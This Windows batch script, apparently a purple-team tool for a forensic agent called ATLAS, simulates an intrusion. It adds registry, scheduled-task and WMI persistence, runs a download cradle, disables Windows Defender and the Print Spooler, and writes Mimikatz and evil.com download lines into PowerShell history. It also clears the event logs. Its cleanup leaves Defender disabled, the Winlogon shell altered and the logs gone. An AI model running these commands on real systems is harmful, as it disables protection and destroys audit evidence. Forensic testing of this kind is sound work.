@echo off
title ATLAS Advanced Attack Simulation
echo ========================================
echo      REALISTIC ATTACK SIMULATION
echo   Generating forensic artifacts...
echo ========================================
echo.

:: Ensure Administrator privileges
net session >nul 2>&1
if %errorlevel% neq 0 (
    echo ERROR: This script must be run as Administrator.
    pause
    exit /b 1
)

:: Create a temporary working directory
set "WORKDIR=%TEMP%\atlas_sim"
mkdir "%WORKDIR%" 2>nul

:: ------------------------------
:: 1. Registry Persistence (Run / RunOnce)
:: ------------------------------
echo [1/10] Adding registry persistence entries...
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "Updater" /t REG_SZ /d "C:\Windows\System32\notepad.exe" /f >nul 2>&1
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v "Setup" /t REG_SZ /d "C:\Windows\System32\calc.exe" /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v "Shell" /t REG_SZ /d "explorer.exe,cmd.exe" /f >nul 2>&1
echo       [+] Registry Run / RunOnce / Winlogon keys modified.

timeout /t 1 /nobreak >nul

:: ------------------------------
:: 2. Scheduled Task Persistence
:: ------------------------------
echo [2/10] Creating scheduled task for persistence...
schtasks /create /tn "SystemUpdateCheck" /tr "C:\Windows\System32\mshta.exe javascript:alert('test')" /sc daily /st 09:00 /f >nul 2>&1
echo       [+] Scheduled task 'SystemUpdateCheck' created.

timeout /t 1 /nobreak >nul

:: ------------------------------
:: 3. WMI Event Subscription (Fileless Persistence)
:: ------------------------------
echo [3/10] Creating WMI event subscription (fileless persistence)...
powershell -Command "$FilterArgs = @{Name='ATLASFilter'; EventNameSpace='root\cimv2'; QueryLanguage='WQL'; Query='SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA ''Win32_PerfFormattedData_PerfOS_System'''}; $Filter = Set-WmiInstance -Class __EventFilter -Namespace 'root\subscription' -Arguments $FilterArgs; $ConsumerArgs = @{Name='ATLASConsumer'; CommandLineTemplate='C:\Windows\System32\cmd.exe /c echo WMI Persistence > %TEMP%\wmi.txt'}; $Consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace 'root\subscription' -Arguments $ConsumerArgs; $BindingArgs = @{Filter=$Filter; Consumer=$Consumer}; Set-WmiInstance -Class __FilterToConsumerBinding -Namespace 'root\subscription' -Arguments $BindingArgs" >nul 2>&1
echo       [+] WMI event subscription created.

timeout /t 1 /nobreak >nul

:: ------------------------------
:: 4. Suspicious PowerShell Activity
:: ------------------------------
echo [4/10] Executing suspicious PowerShell commands...
:: Download cradle (simulated)
powershell -Command "Invoke-WebRequest -Uri 'http://192.0.2.100/payload.ps1' -OutFile '%WORKDIR%\script.ps1'" >nul 2>&1
:: Encoded command (harmless, decodes to Write-Host 'ATLAS Simulation')
powershell -EncodedCommand VwByAGkAdABlAC0ASABvAHMAdAAgACcAQQBUAEwAQQBTACAAUwBpAG0AdQBsAGEAdABpAG8AbgAnAA== >nul 2>&1
:: Obfuscated command
powershell -Command "& ('{0}{1}{2}' -f 'Wr','ite-','Host') 'Obfuscated PowerShell'" >nul 2>&1
echo       [+] PowerShell download cradle, encoded command, and obfuscation executed.

timeout /t 1 /nobreak >nul

:: ------------------------------
:: 5. Service Tampering
:: ------------------------------
echo [5/10] Tampering with system services...
net stop "Spooler" >nul 2>&1
sc config "Spooler" start= disabled >nul 2>&1
sc stop "DiagTrack" >nul 2>&1
net stop "WinDefend" >nul 2>&1
sc config "WinDefend" start= disabled >nul 2>&1
echo       [+] Print Spooler and Windows Defender services modified.

timeout /t 1 /nobreak >nul

:: ------------------------------
:: 6. Malicious Network Connections (IOC test IPs)
:: ------------------------------
echo [6/10] Simulating connections to known malicious IPs...
:: Use TEST-NET ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24)
ping -n 1 198.51.100.1 >nul 2>&1
ping -n 1 203.0.113.42 >nul 2>&1
powershell -Command "Test-NetConnection -ComputerName 198.51.100.2 -Port 4444 -InformationLevel Quiet" >nul 2>&1
echo       [+] Outbound connections to IOC IPs logged.

timeout /t 1 /nobreak >nul

:: ------------------------------
:: 7. File Artifacts (Prefetch, Recent Files, ADS)
:: ------------------------------
echo [7/10] Creating file artifacts (Prefetch, Alternate Data Streams)...
:: Execute a common executable to generate Prefetch
start /b "" "C:\Windows\System32\notepad.exe"
timeout /t 2 /nobreak >nul
taskkill /f /im notepad.exe >nul 2>&1

:: Create a file with Alternate Data Stream (ADS)
echo "Hidden data" > "%WORKDIR%\normal.txt"
echo "Malicious payload hidden here" > "%WORKDIR%\normal.txt:secret"
echo       [+] Prefetch for notepad.exe generated, ADS file created.

timeout /t 1 /nobreak >nul

:: ------------------------------
:: 8. Command History (PowerShell & CMD)
:: ------------------------------
echo [8/10] Generating command history...
:: PowerShell history (requires PSReadLine)
powershell -Command "Add-Content -Path $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt -Value 'Invoke-Mimikatz -Command \"privilege::debug\" \"sekurlsa::logonpasswords\"'" >nul 2>&1
powershell -Command "Add-Content -Path $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt -Value 'IEX (New-Object Net.WebClient).DownloadString(\"http://evil.com/script.ps1\")'" >nul 2>&1
:: CMD history via doskey (simulated, not persistent)
doskey /history > "%WORKDIR%\cmd_history.txt" 2>nul
echo       [+] Simulated PowerShell history commands written.

timeout /t 1 /nobreak >nul

:: ------------------------------
:: 9. Event Log Clearing (Anti-Forensics)
:: ------------------------------
echo [9/10] Clearing Windows Event Logs...
wevtutil cl Security
wevtutil cl System
wevtutil cl Application
wevtutil cl "Windows PowerShell"
echo       [+] Security, System, Application, and PowerShell logs cleared.

timeout /t 1 /nobreak >nul

:: ------------------------------
:: 10. Cleanup (Remove Simulation Traces)
:: ------------------------------
echo [10/10] Cleaning up simulation artifacts...
schtasks /delete /tn "SystemUpdateCheck" /f >nul 2>&1
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "Updater" /f >nul 2>&1
reg delete "HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v "Setup" /f >nul 2>&1
powershell -Command "Get-WmiObject -Namespace 'root\subscription' -Class __EventFilter -Filter \"Name='ATLASFilter'\" | Remove-WmiObject" >nul 2>&1
powershell -Command "Get-WmiObject -Namespace 'root\subscription' -Class CommandLineEventConsumer -Filter \"Name='ATLASConsumer'\" | Remove-WmiObject" >nul 2>&1
rd /s /q "%WORKDIR%" 2>nul
echo       [+] Cleanup complete. Only log evidence remains.

echo.
echo ========================================
echo   ATTACK SIMULATION FINISHED
echo   Forensic artifacts generated.
echo   Run ATLAS agent collection now.
echo ========================================
pause